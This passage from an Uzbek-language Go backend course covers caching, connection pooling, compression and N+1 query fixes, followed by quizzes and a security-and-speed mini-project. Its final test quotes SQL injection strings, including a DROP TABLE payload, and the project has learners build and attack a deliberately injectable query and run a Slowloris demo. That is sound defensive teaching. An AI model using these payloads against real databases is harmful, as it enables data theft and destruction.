fmt.Printf("Bajarish vaqti: %v\n", time.Since(boshlanish))
```

Jiddiyroq ish uchun `pprof` (Go profiler) CPU va xotira "issiq nuqtalari"ni ko'rsatadi. Benchmark yozib, aniq raqam olasiz:

```go
// server_test.go
func BenchmarkQidir(b *testing.B) {
	for i := 0; i < b.N; i++ {
		qidir(db, "Osh")
	}
}
```

```bash
go test -bench=. -benchmem
```

Raqamsiz optimizatsiya — qorong'uda o'q otish. **Avval o'lchang.**

### Texnika 1: Caching (eng kuchli qurol)

1-modulda API caching'ni ko'rgandik. Bu — optimizatsiyaning eng samarali usuli, chunki **eng tez so'rov — umuman qilinmagan so'rov**. Bir necha daraja:

- **Client/browser cache** (`Cache-Control`, `ETag`) — 1.4'da ko'rdik.
- **CDN cache** — rasm, CSS, JS kabi o'zgarmas fayllarni dunyo bo'ylab tarqatilgan serverlarda saqlash; foydalanuvchiga eng yaqinidan beriladi.
- **Server-side cache** (masalan, Redis) — qimmat hisob-kitob yoki DB so'rovi natijasini xotirada saqlab, qayta so'ralganda tayyor javob berish.

Server tomonidagi oddiy cache misoli:

```go
// oddiy in-memory cache
var (
	cache   = make(map[string][]byte)
	cacheMu sync.RWMutex
)

func restoranlarHandler(w http.ResponseWriter, r *http.Request) {
	kalit := r.URL.String()

	cacheMu.RLock()
	if data, bor := cache[kalit]; bor {
		cacheMu.RUnlock()
		w.Header().Set("X-Cache", "HIT") // cache'dan keldi
		w.Write(data)
		return
	}
	cacheMu.RUnlock()

	// Cache'da yo'q — qimmat ishni bajaramiz (masalan, DB so'rovi)
	data := qimmatDBSorovi()

	cacheMu.Lock()
	cache[kalit] = data
	cacheMu.Unlock()

	w.Header().Set("X-Cache", "MISS") // birinchi marta hisoblandi
	w.Write(data)
}
```

Birinchi so'rov `MISS` (hisoblandi va saqlandi), keyingilari `HIT` (tayyordan olindi) — chaqmoqday tez. Diqqat: cache'ni qachon "eskirgan" deb yangilash (invalidation) — dasturlashning eng qiyin masalalaridan biri. Restoran yopilsa, cache'dagi "ochiq" ma'lumot noto'g'ri bo'lib qoladi (1.4'dagi ogohlantirish).

### Texnika 2: Connection Pooling

2-modulda ko'rdik: TCP ulanish ochish qimmat (handshake). Har DB so'rovi yoki HTTP chaqiruvi uchun yangi ulanish ochish — isrof. **Connection pool** — bir marta bir necha ulanish ochib, ularni qayta-qayta ishlatish. Go'ning `database/sql` va `http.Client`'i buni avtomatik qiladi, lekin sozlash kerak:

```go
db.SetMaxOpenConns(25)   // maksimal ochiq ulanish
db.SetMaxIdleConns(10)   // bo'sh turadigan (qayta ishlatishga tayyor)
db.SetConnMaxLifetime(5 * time.Minute)
```

Choyxona misolini eslang: har mijozga yangi choynak sotib olmaysiz — bir necha choynakni yuvib, qayta ishlatasiz. Pool ham shunday.

### Texnika 3: Compression (siqish)

Katta javoblarni (JSON, HTML) siqib yuborish trafikni keskin kamaytiradi. Client `Accept-Encoding: gzip` deb so'rasa, server javobni gzip bilan siqib, `Content-Encoding: gzip` bilan yuboradi. Matn odatda 70-90% siqiladi:

```go
import "github.com/klauspost/compress/gzhttp"
// yoki qo'lda gzip.Writer bilan
handler := gzhttp.GzipHandler(mux)
```

100 KB JSON → ~15 KB bo'lib ketadi. Sekin mobil internetda bu — sezilarli tezlik.

### Texnika 4: N+1 muammosini yechish

Bu — backend'ning eng keng tarqalgan sekinlik sababi. TezYetkaz'da 100 ta buyurtmani ko'rsatmoqchisiz, va har biri uchun alohida DB so'rovi bilan restoran nomini olasiz:

```go
// XATO — N+1 so'rov
buyurtmalar := getBuyurtmalar()        // 1 so'rov
for _, b := range buyurtmalar {
	b.Restoran = getRestoran(b.RestoranID) // har biri uchun +1 so'rov = 100 ta!
}
// Jami: 1 + 100 = 101 so'rov
```

To'g'ri yo'l — bitta so'rovda hammasini olish (`JOIN` yoki `WHERE id IN (...)`):

```go
// TO'G'RI — 2 so'rov
buyurtmalar := getBuyurtmalar()              // 1 so'rov
restoranlar := getRestoranlarByIDs(idlar)    // 1 so'rov (WHERE id IN (...))
// Jami: 2 so'rov
```

101 so'rovdan 2 so'rovga. Bu — o'nlab marta tezroq, ayniqsa DB tarmoq ortida bo'lsa (har so'rov = round-trip).

> **🔧 Kapot ostida**
>
> Nega N+1 shunchalik qimmat? Har bir DB so'rovi shunchaki funksiya chaqiruvi emas — u tarmoq orqali boradi (2-modul: TCP round-trip), DB'da parse bo'ladi, ijro rejasi tuziladi, natija qaytadi. Agar DB serveringiz ilova serveridan 1ms uzoqlikda bo'lsa, 100 ta ketma-ket so'rov = kamida 100ms faqat tarmoqda kutish — hisob-kitobni hisobga olmaganda. Bitta `JOIN` so'rovi esa bir round-trip. Shuning uchun "kod tez ko'rinadi, lekin sahifa sekin" muammosining sababi ko'pincha ko'zga ko'rinmas N+1 — CPU emas, tarmoq round-trip'lari. `pprof`da bu ko'rinmaydi, DB so'rov logini yoki APM asbobini ko'rish kerak. Optimizatsiyada eng katta yutuq odatda algoritmda emas, **so'rovlar sonini kamaytirishda**.

> **⚠️ Amaliyotda**
>
> Eng katta optimizatsiya xatosi — **erta optimizatsiya** (premature optimization). Dasturchi kodni o'qib bo'lmas darajada murakkablashtiradi, "tez bo'lsin" deb — lekin o'sha kod umuman "issiq nuqta" emas edi, sekinlik butunlay boshqa joyda (masalan, N+1 yoki cache yo'qligida) edi. Natija: murakkab, xatolarga to'la, lekin baribir sekin kod. To'g'ri tartib: (1) ishlaydigan, sodda kod yoz; (2) sekin bo'lsa — **o'lcha** (`pprof`, benchmark, DB log); (3) faqat aniqlangan issiq nuqtani tuzat; (4) yana o'lcha, yaxshilanganini tasdiqla. "Menimcha shu sekin"ga emas, raqamga ishoning. Va eslang: eng tez kod — bajarilmagan kod (cache), eng tez so'rov — qilinmagan so'rov.

### 📝 O'zingizni sinang

**Test**

1. Optimizatsiyaning oltin qoidasi nima?
   A) Hamma narsani oldindan tez qilish
   B) Avval o'lchash, keyin tuzatish
   C) Ko'proq server sotib olish
   D) Kodni murakkablashtirish

2. Nega caching eng samarali optimizatsiya?
   A) Kodni soddalashtiradi
   B) Eng tez so'rov — umuman qilinmagan so'rov
   C) Xavfsizlikni oshiradi
   D) DNS'ni tezlashtiradi

3. Connection pooling nima muammoni hal qiladi?
   A) Shifrlashni
   B) Har so'rovga yangi (qimmat) TCP ulanish ochishni — ularni qayta ishlatadi
   C) SQL injection'ni
   D) DNS cache'ni

4. N+1 muammosi nima?
   A) Bitta so'rov o'rniga ro'yxatning har elementi uchun alohida so'rov (1 + N)
   B) Bir sekundda N so'rov
   C) N marta shifrlash
   D) N ta server

5. Nega N+1 shunchalik sekin?
   A) CPU'ni yeydi
   B) Har so'rov tarmoq round-trip'i — 100 ketma-ket so'rov = 100 round-trip kutish
   C) Ko'p xotira
   D) Shifrlash qimmat

6. "Erta optimizatsiya" nega yomon?
   A) Sekin
   B) O'lchamasdan, noto'g'ri joyni "tuzatib", kodni murakkablashtiradi, lekin sekinlik boshqa joyda qoladi
   C) Ko'p pul talab qiladi
   D) Xavfsiz emas

**Amaliy topshiriq**

1. 3.3'dagi serveringizga in-memory cache qo'shing (yuqoridagi misol kabi) va javobga `X-Cache: HIT/MISS` header'ini qo'shing. `curl -v` bilan bir xil URL'ni ikki marta so'rang — birinchisi `MISS`, ikkinchisi `HIT` bo'ldimi? Vaqt farqini `time.Since` bilan o'lchang.
2. N+1'ni o'z ko'zingiz bilan ko'ring: DB so'rovlarini logga chiqaradigan kichik dastur yozing. Avval N+1 usulda (sikl ichida so'rov), keyin `WHERE id IN (...)` usulda bajaring. Har biri necha so'rov qildi va qancha vaqt oldi?
3. Katta JSON qaytaruvchi endpoint'ga gzip qo'shing. `curl -H "Accept-Encoding: gzip" ... | wc -c` bilan siqilgan hajmni, `curl ... | wc -c` bilan siqilmaganini o'lchang. Necha foiz tejaldi?

**Mulohaza savollari**

1. "Avval o'lchang" qoidasi debug qilishdagi (agar `forge-debugger` ni bilsangiz) "avval reproduksiya qil" qoidasiga qanday o'xshaydi? Ikkalasi ham qanday umumiy tamoyilga tayanadi?
2. Caching kuchli, lekin cache invalidation qiyin. Restoran "ochiq/yopiq" holatini cache qilsangiz qanday muammo bo'ladi? Qaysi ma'lumotni cache qilish xavfsiz?
3. Xavfsizlik (3.1-3.3) va tezlik (3.4) ba'zan ziddiyatga tushadi (masalan, shifrlash CPU yeydi). TezYetkaz kabi tizimda bu muvozanatni qanday saqlaysiz — hech qachon xavfsizlikni tezlik uchun qurbon qilib bo'ladimi?

---

## Xulosa

- **Encryption/TLS** uch narsani beradi: maxfiylik, yaxlitlik, autentifikatsiya. `http://` — otkritka, `https://` — muhrlangan konvert. TLS asimmetrik shifrlash bilan xavfsiz simmetrik kalit almashadi, keyin tez simmetrik bilan suhbat quradi. Sertifikat + CA ishonch zanjiri "gaplashayotgan server haqiqiy" ekanini kafolatlaydi.
- **Hujumlar** umumiy ildizga ega — **data/code chegarasining buzilishi**. SQL injection (kiritishni so'rov matniga yopishtirish), XSS (kiritishni HTMLga yopishtirish), DoS/Slowloris (resurslarni bo'g'ish).
- **Himoya** shu ildizni yopadi: **prepared statement** (data/so'rov ajratish), **`html/template`** (avtomatik escape), **timeout + limit** (Slowloris'ga qarshi). Umumiy qatlamlar: HTTPS majburiy, xavfsizlik header'lari, auth/authz (IDOR'ga qarshi), least privilege, sezgir ma'lumotni log qilmaslik. Doim kutubxonaga ishoning, "qora ro'yxat" yozmang.
- **Optimizatsiya**: avval **o'lcha** (`pprof`, benchmark, DB log), keyin tuzat. Eng kuchli qurollar: **caching** (qilinmagan so'rov — eng tez), **connection pooling** (ulanishni qayta ishlatish), **compression** (gzip), **N+1'ni yechish** (`JOIN`/`IN`). Erta optimizatsiyadan qoching.
- Xavfsizlik va tezlik — birinchi qatordan o'ylanadigan narsa, "keyinroq" emas. Ikkalasi ko'pincha bir joyda uchrashadi (TLS 1.3, prepared statement).

## 🏁 Modul yakuniy sinovi

**Test**

1. TLS'ning uchta kafolatini ayting va TezYetkaz falokatida qaysi biri buzilgan edi.
2. TLS nega ham asimmetrik, ham simmetrik shifrlashdan foydalanadi? Har biri qayerda ishlatiladi?
3. Self-signed sertifikat bilan real CA imzolagan sertifikat orasidagi farq nima? Brauzer nega birinchisiga ogohlantirish beradi?
4. `' OR '1'='1` va `'; DROP TABLE restoranlar; --` — har biri qanday ishlaydi va nega?
5. XSS va SQL injection'ning umumiy ildizini ayting. Bu ildiz himoya strategiyasini qanday belgilaydi?
6. Slowloris hujumini tushuntiring va uni to'xtatadigan aniq server sozlamasini ayting.
7. Nega "foydalanuvchi kiritgan matndan `<script>`ni olib tashlash" (qora ro'yxat) ishlamaydi?
8. Prepared statement SQL injection'ni nega **butunlay** yopadi? Kapot ostida nima bo'ladi?
9. IDOR hujumi nima va uni qanday oldini olasiz?
10. Optimizatsiyaning oltin qoidasi nima? Nega "menimcha bu sekin" xavfli asos?
11. N+1 muammosini tushuntiring va uni yechish yo'lini ayting. Nega u CPU emas, tarmoq muammosi?
12. Caching'ning uch darajasini (browser, CDN, server) ayting. Cache invalidation nega qiyin?

**Mini-loyiha**

2-moduldagi TezYetkaz serverini oling va uni **xavfsiz va tez** qiling. Bu safar `net/http` ishlatsangiz bo'ladi (kapotni allaqachon bilasiz):

1. **Shifrlash:** Serverni HTTPS'ga o'tkazing (self-signed sertifikat bilan). `http://` so'rovlarni `https://`ga yo'naltiring. `HSTS` header qo'shing.
2. **Hujum va himoya:**
   - SQLite bilan restoran qidiruvini qo'shing. Avval **zaif** (string birlashtirish) yozing, injection bilan sinang, keyin **prepared statement** bilan tuzating.
   - Sharh qo'shish endpoint'ini `html/template` bilan XSS'dan himoyalang. `<script>` yuborib tekshiring.
   - Serverga `ReadHeaderTimeout`, `ReadTimeout`, `MaxHeaderBytes` qo'ying. `slowloris_demo.go` bilan sinang.
3. **Optimizatsiya:**
   - Restoranlar ro'yxatiga in-memory cache va `X-Cache` header qo'shing.
   - gzip compression yoqing.
   - Ataylab N+1 yozib, uni `WHERE id IN (...)` bilan tuzating; har biri necha so'rov qilishini logga chiqaring.

Har bir qadamdan keyin **o'lchang** — hujum ishladimi/to'xtadimi, javob qancha tez keldi. Yakunda bir sahifada "avval/keyin" jadvalini yozing: xavfsizlik (zaifliklar yopildi) va tezlik (ms/so'rovlar soni). Bu — real muhandislik hisoboti. Keyingi modulda serveringiz oldiga **reverse proxy** qo'yib, rate limiting va circuit breaker qo'shamiz — himoya va tezlikni yangi qatlamga chiqaramiz.
